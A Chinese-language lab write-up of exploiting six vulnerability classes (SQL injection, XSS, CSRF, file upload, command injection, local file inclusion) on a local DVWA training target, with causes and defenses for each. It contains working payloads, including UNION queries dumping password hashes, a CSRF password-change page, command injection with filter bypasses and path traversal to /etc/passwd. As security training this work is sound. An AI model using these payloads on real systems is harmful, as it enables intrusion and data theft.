# DVWA 基础漏洞复现综合实验报告

# 1. 实验简介

本实验基于 DVWA（Damn Vulnerable Web Application）搭建本地 Web 安全测试环境，按照学习顺序对常见 Web 基础漏洞进行复现与分析。

本次整合实验包含以下漏洞类型：

1. SQL Injection SQL 注入
2. XSS 跨站脚本攻击
3. CSRF 跨站请求伪造
4. File Upload 文件上传漏洞
5. Command Injection 命令执行漏洞
6. File Inclusion 文件包含漏洞

本实验主要目标是理解常见 Web 漏洞的产生原因、利用方式、测试流程和防御方法，同时熟悉 Burp Suite 抓包、参数分析和请求重放等基础安全测试流程。

---

# 2. 实验环境

| 组件 | 说明 |
|---|---|
| 操作系统 | Windows 11 |
| 靶场环境 | DVWA |
| 容器环境 | Docker Desktop |
| 抓包工具 | Burp Suite Community Edition |
| 浏览器 | Google Chrome / Burp 内置浏览器 |
| 数据库 | MySQL / MariaDB |
| 安全等级 | Low / Medium |

DVWA 启动后访问地址：

```text
http://localhost:4280
```

默认账号：

```text
admin
```

默认密码：

```text
password
```

---

# 3. SQL Injection SQL 注入实验

## 3.1 漏洞原理

SQL Injection 是由于后端程序在构造 SQL 查询语句时，将用户输入直接拼接到 SQL 语句中，导致攻击者可以通过构造特殊输入改变原 SQL 语句的执行逻辑。

例如后端代码可能类似：

```sql
SELECT first_name, last_name FROM users WHERE user_id = '$id';
```

如果用户输入没有被过滤或参数化处理，攻击者就可以通过单引号、注释符、UNION 查询等方式改变查询逻辑。

SQL 注入攻击的目标是数据库，可能造成数据泄露、认证绕过、数据篡改等问题。

---

## 3.2 实验步骤

### 3.2.1 进入 SQL Injection 页面

将 DVWA Security 设置为 Low，进入 SQL Injection 页面。

首先输入正常 ID：

```text
1
```

观察页面返回用户信息，说明后端根据用户输入执行了数据库查询。

---

### 3.2.2 使用 Burp Suite 抓包

通过 Burp Suite 抓取请求，观察参数传递方式。

常见请求参数为：

```text
id=1
```

该参数就是 SQL 注入测试点。

---

### 3.2.3 判断字段数

使用 ORDER BY 判断当前 SQL 查询返回字段数量：

```sql
1' ORDER BY 1 #
1' ORDER BY 2 #
1' ORDER BY 3 #
```

如果 `ORDER BY 1` 和 `ORDER BY 2` 正常，而 `ORDER BY 3` 报错，说明当前查询字段数为 2。

---

### 3.2.4 UNION SELECT 联合查询

字段数确定后，使用 UNION SELECT 测试：

```sql
1' UNION SELECT 1,2 #
```

如果页面正常回显 `1` 和 `2`，说明可以通过 UNION 查询控制页面输出。

---

### 3.2.5 枚举数据库信息

使用以下 Payload 获取当前数据库名和数据库版本：

```sql
1' UNION SELECT database(),version() #
```

该步骤用于验证攻击者可以通过 SQL 注入读取数据库环境信息。

---

### 3.2.6 提取用户信息

使用以下 Payload 查询用户表：

```sql
1' UNION SELECT user,password FROM users #
```

如果页面返回用户名和密码哈希，说明攻击者可以通过 SQL 注入读取敏感数据。

---

## 3.3 实验结果

本实验成功完成：

- 字段数判断；
- UNION SELECT 联合查询；
- 数据库信息枚举；
- 用户名和密码哈希提取。

说明 Low 等级下 SQL Injection 页面存在明显的 SQL 注入漏洞。

---

## 3.4 漏洞危害

SQL 注入可能造成：

- 数据库信息泄露；
- 用户名和密码哈希泄露；
- 登录绕过；
- 数据被篡改或删除；
- 数据库权限扩大；
- 严重情况下可能进一步影响服务器安全。

---

## 3.5 防御建议

1. 使用预编译语句；
2. 使用参数化查询；
3. 不直接拼接 SQL；
4. 对输入进行白名单校验；
5. 限制数据库账号权限；
6. 关闭详细 SQL 错误回显；
7. 对敏感数据进行加密或哈希存储。

---

# 4. XSS 跨站脚本攻击实验

## 4.1 漏洞原理

XSS 全称 Cross-Site Scripting，中文为跨站脚本攻击。

XSS 是由于网站没有正确处理用户输入和页面输出，导致攻击者注入的 JavaScript 代码被浏览器执行。

XSS 攻击的主要目标是用户浏览器。

常见类型包括：

| 类型 | 说明 |
|---|---|
| Reflected XSS | Payload 通过请求参数传入，并立即在响应页面中执行 |
| Stored XSS | Payload 被保存到服务器中，其他用户访问页面时触发 |
| DOM XSS | 漏洞发生在前端 JavaScript 对 DOM 的处理过程中 |

---

## 4.2 Reflected XSS 实验

进入 XSS Reflected 页面，输入：

```html
<script>alert(1)</script>
```

如果浏览器弹窗，说明用户输入被页面直接输出并作为 JavaScript 执行。

通过 Burp 抓包可以观察到 Payload 是通过请求参数传入的。

反射型 XSS 的特点是：Payload 不会被长期保存，只在当前请求响应中触发。

---

## 4.3 Stored XSS 实验

进入 XSS Stored 页面，在留言区域提交：

```html
<img src=1 onerror=alert(1)>
```

如果提交后页面触发弹窗，并且刷新页面后仍然触发，说明 Payload 被保存到服务器中。

存储型 XSS 的危害更大，因为其他用户访问同一页面时也可能触发恶意脚本。

---

## 4.4 DOM XSS 实验

DOM XSS 主要发生在前端 JavaScript 处理用户输入时。

常见危险点包括：

```text
location.href
document.URL
innerHTML
eval
```

如果前端脚本将 URL 参数直接写入 DOM，攻击者就可能通过构造 URL 触发 XSS。

---

## 4.5 XSS 过滤与绕过

当网站过滤 `<script>` 标签时，可以尝试事件属性方式：

```html
<img src=1 onerror=alert(1)>
```

该 Payload 利用了图片加载失败时触发 `onerror` 事件执行 JavaScript。

这说明简单黑名单过滤不可靠。

---

## 4.6 实验结果

本实验完成了：

- Reflected XSS 弹窗验证；
- Stored XSS 持久化验证；
- DOM XSS 测试；
- XSS 过滤与绕过；
- Burp 抓包分析 XSS 请求。

---

## 4.7 漏洞危害

XSS 可能造成：

- 窃取用户 Cookie；
- 伪造用户操作；
- 页面内容篡改；
- 钓鱼攻击；
- 传播恶意脚本；
- 配合其他漏洞扩大攻击面。

---

## 4.8 防御建议

1. 对用户输入进行过滤；
2. 对页面输出进行 HTML 实体编码；
3. 设置 Cookie 的 HttpOnly 属性；
4. 使用 CSP 内容安全策略；
5. 避免使用 innerHTML；
6. 对富文本内容使用安全过滤库；
7. 根据上下文分别进行 HTML、JavaScript、URL 编码。

---

# 5. CSRF 跨站请求伪造实验

## 5.1 漏洞原理

CSRF 全称 Cross-Site Request Forgery，中文为跨站请求伪造。

CSRF 的核心是攻击者诱导已登录用户访问恶意页面，使用户浏览器在携带 Cookie 的情况下向目标网站发起敏感请求。

CSRF 利用的是用户登录态，而不是直接获取用户密码。

---

## 5.2 实验步骤

进入 CSRF 页面，正常修改密码为：

```text
123456
```

使用 Burp 抓包后可以看到请求类似：

```http
GET /vulnerabilities/csrf/?password_new=123456&password_conf=123456&Change=Change
```

其中关键参数为：

```text
password_new
password_conf
Change
```

然后构造恶意 HTML 页面：

```html
<!DOCTYPE html>
<html>
<head>
    <meta charset="UTF-8">
    <title>CSRF Test Page</title>
</head>
<body>
    <h1>CSRF Test Page</h1>
    <p>如果用户已经登录 DVWA，打开该页面后会自动触发修改密码请求。</p>

    <script>
        window.location.href = "http://localhost:4280/vulnerabilities/csrf/?password_new=123456&password_conf=123456&Change=Change";
    </script>
</body>
</html>
```

当用户已经登录 DVWA 时，打开该 HTML 页面，浏览器会自动携带 Cookie 访问修改密码链接，从而触发 CSRF 请求。

---

## 5.3 实验结果

本实验成功完成：

- 正常修改密码请求抓包；
- 分析 CSRF 请求参数；
- 构造恶意 HTML 页面；
- 自动触发修改密码请求。

说明在缺少 CSRF Token 的情况下，敏感操作可能被伪造。

---

## 5.4 漏洞危害

CSRF 可能导致：

- 修改用户密码；
- 修改邮箱；
- 发起转账；
- 修改用户资料；
- 执行用户权限内的敏感操作。

---

## 5.5 防御建议

1. 使用 CSRF Token；
2. 敏感操作使用 POST 并配合 Token；
3. 校验 Origin 和 Referer；
4. 设置 SameSite Cookie；
5. 高危操作要求二次验证；
6. 修改密码时要求输入原密码。

---

# 6. File Upload 文件上传漏洞实验

## 6.1 漏洞原理

文件上传漏洞是由于网站没有严格校验上传文件类型、文件内容和执行权限，导致攻击者可以上传可执行脚本文件。

如果上传目录可以被 Web 访问，并且允许脚本执行，攻击者上传的 PHP 文件就可能被服务器执行。

---

## 6.2 Low 等级实验

首先上传正常图片，确认上传功能可用。

文件上传请求通常使用：

```text
multipart/form-data
```

Burp 抓包时可以看到类似字段：

```http
Content-Disposition: form-data; name="uploaded"; filename="test.png"
Content-Type: image/png
```

然后准备 PHP 测试文件：

```php
<?php
echo "File upload test success";
?>
```

上传后访问：

```text
http://localhost:4280/hackable/uploads/upload_test.php
```

如果页面显示：

```text
File upload test success
```

说明 PHP 文件被成功上传并执行。

---

## 6.3 Medium 等级绕过

Medium 等级下直接上传 PHP 文件可能被拦截。

在 Burp 中抓取上传请求，将：

```http
Content-Type: application/octet-stream
```

修改为：

```http
Content-Type: image/jpeg
```

如果上传成功，说明服务端主要依赖客户端传来的 Content-Type 判断文件类型。

但是 Content-Type 是客户端可控字段，可以被 Burp 修改，因此不能作为唯一校验依据。

---

## 6.4 实验结果

本实验完成了：

- 正常图片上传；
- 文件上传请求抓包；
- Low 等级 PHP 文件上传与执行；
- Medium 等级上传拦截；
- 修改 Content-Type 绕过检测。

---

## 6.5 漏洞危害

文件上传漏洞可能导致：

- 上传 WebShell；
- 服务器端代码执行；
- 网站页面篡改；
- 敏感文件泄露；
- 配合命令执行扩大攻击面。

---

## 6.6 防御建议

1. 使用文件类型白名单；
2. 检查文件后缀；
3. 检查文件真实内容；
4. 不信任客户端 Content-Type；
5. 上传后重命名文件；
6. 上传目录禁止脚本执行；
7. 上传文件存储到 Web 根目录之外；
8. 限制文件大小；
9. 对上传文件进行安全扫描。

---

# 7. Command Injection 命令执行漏洞实验

## 7.1 漏洞原理

命令执行漏洞是由于后端将用户输入直接拼接进系统命令中执行，导致攻击者可以让服务器执行额外系统命令。

例如网站本来只想执行：

```bash
ping 127.0.0.1
```

如果用户输入：

```text
127.0.0.1; whoami
```

实际执行可能变成：

```bash
ping 127.0.0.1; whoami
```

这样服务器就会额外执行 `whoami` 命令。

---

## 7.2 Low 等级实验

进入 Command Injection 页面，输入：

```text
127.0.0.1
```

页面返回 ping 结果，说明后端执行了系统 ping 命令。

随后输入：

```text
127.0.0.1; whoami
```

如果返回：

```text
www-data
```

说明命令执行成功。

继续测试：

```text
127.0.0.1; pwd
127.0.0.1; id
127.0.0.1; uname -a
```

这些命令用于查看当前执行目录、用户权限和系统信息。

---

## 7.3 Burp 中的编码问题

在 HTTP 请求参数中：

```text
&
```

是参数分隔符。

如果需要在 Burp 中传递：

```text
&&
```

应写成 URL 编码：

```text
%26%26
```

例如：

```text
ip=127.0.0.1+%26%26+whoami&Submit=Submit
```

---

## 7.4 Medium 等级绕过

Medium 等级可能过滤：

```text
&&
;
```

但如果没有过滤管道符：

```text
|
```

则可以尝试：

```text
127.0.0.1 | whoami
```

如果返回 `www-data`，说明简单黑名单过滤被绕过。

---

## 7.5 实验结果

本实验完成了：

- 正常 ping 测试；
- Burp 抓包分析；
- 使用分号执行系统命令；
- 使用 whoami、pwd、id、uname -a 查看执行环境；
- Medium 等级过滤测试；
- 管道符绕过测试。

---

## 7.6 漏洞危害

命令执行漏洞可能导致：

- 获取服务器当前用户；
- 查看服务器路径；
- 获取系统信息；
- 读取敏感文件；
- 写入恶意文件；
- 进一步发展为 RCE；
- 严重时可能导致服务器被控制。

---

## 7.7 防御建议

1. 避免直接调用系统命令；
2. 不要将用户输入拼接进系统命令；
3. 使用白名单校验参数；
4. 使用安全 API 替代系统命令；
5. 使用 escapeshellarg / escapeshellcmd；
6. Web 服务使用低权限用户运行；
7. 对敏感功能进行日志审计。

---

# 8. File Inclusion 文件包含漏洞实验

## 8.1 漏洞原理

文件包含漏洞是由于后端根据用户传入的参数加载文件，但没有严格限制文件路径，导致攻击者可以控制被包含的文件。

常见类型包括：

| 类型 | 说明 |
|---|---|
| LFI | 本地文件包含 |
| RFI | 远程文件包含 |

本实验主要测试 LFI 本地文件包含。

---

## 8.2 Low 等级实验

进入 File Inclusion 页面，点击正常文件：

```text
file1.php
```

观察 URL：

```text
?page=file1.php
```

说明后端会根据 `page` 参数加载文件。

然后尝试：

```text
?page=../../../../../etc/passwd
```

如果页面显示：

```text
root:x:0:0:root:/root:/bin/bash
www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin
```

说明成功读取 `/etc/passwd`，LFI 成功。

---

## 8.3 路径穿越说明

`../` 表示返回上一级目录。

多层 `../` 可以从当前 Web 目录逐级返回到系统根目录，再读取目标文件：

```text
../../../../../etc/passwd
```

这种方式也叫路径穿越。

---

## 8.4 Medium 等级绕过

Medium 等级可能过滤：

```text
../
```

可以尝试路径变形：

```text
....//....//....//....//....//etc/passwd
```

如果服务端只是简单删除 `../`，那么 `....//` 经过处理后可能重新形成 `../`，从而绕过过滤。

---

## 8.5 实验结果

本实验完成了：

- 正常文件包含；
- page 参数分析；
- 路径穿越读取 `/etc/passwd`；
- Burp 抓取 LFI 请求；
- Medium 等级过滤测试；
- 路径变形绕过。

---

## 8.6 漏洞危害

文件包含漏洞可能导致：

- 读取系统敏感文件；
- 泄露网站源码；
- 泄露数据库配置；
- 泄露日志文件；
- 配合日志投毒造成代码执行；
- 配合文件上传扩大攻击面。

---

## 8.7 防御建议

1. 不直接使用用户输入作为 include 路径；
2. 使用白名单限制可包含文件；
3. 使用 realpath 校验真实路径；
4. 限制文件包含目录；
5. 禁止路径穿越符号；
6. 关闭远程文件包含配置；
7. 不允许包含上传目录中的文件；
8. 控制敏感文件权限。

---

# 9. 综合分析

本次 DVWA 基础漏洞复现实验覆盖了 Web 安全学习中常见的基础漏洞类型。

不同漏洞攻击目标不同：

| 漏洞类型 | 主要攻击目标 |
|---|---|
| SQL Injection | 数据库 |
| XSS | 用户浏览器 |
| CSRF | 用户登录态 |
| File Upload | 文件处理和上传目录 |
| Command Injection | 服务器系统命令环境 |
| File Inclusion | 服务器文件系统 |

通过对这些漏洞的学习，可以建立 Web 安全测试的基础思维：

1. 找到用户可控输入点；
2. 判断输入进入了哪个执行环境；
3. 构造 Payload 验证漏洞；
4. 使用 Burp 抓包分析请求；
5. 观察返回结果；
6. 总结漏洞成因和防御方式。

---

# 10. 实验总结

本实验按照学习顺序完成了：

```text
SQL Injection
XSS
CSRF
File Upload
Command Injection
File Inclusion
```

通过本实验，掌握了：

- DVWA 靶场环境使用；
- Burp Suite 抓包分析；
- SQL 注入基础测试流程；
- XSS 常见类型和绕过思路；
- CSRF 请求伪造原理；
- 文件上传漏洞和 Content-Type 绕过；
- 命令执行漏洞和连接符绕过；
- 文件包含漏洞和路径穿越；
- 常见 Web 漏洞的防御方法。

本项目适合作为 Web 安全基础学习阶段的综合实验项目，也可以作为个人 GitHub 项目展示。

---

# 11. 免责声明

本项目仅用于 Web 安全学习、漏洞复现和安全研究，所有实验均在本地 DVWA 靶场环境中完成，禁止用于任何未授权目标。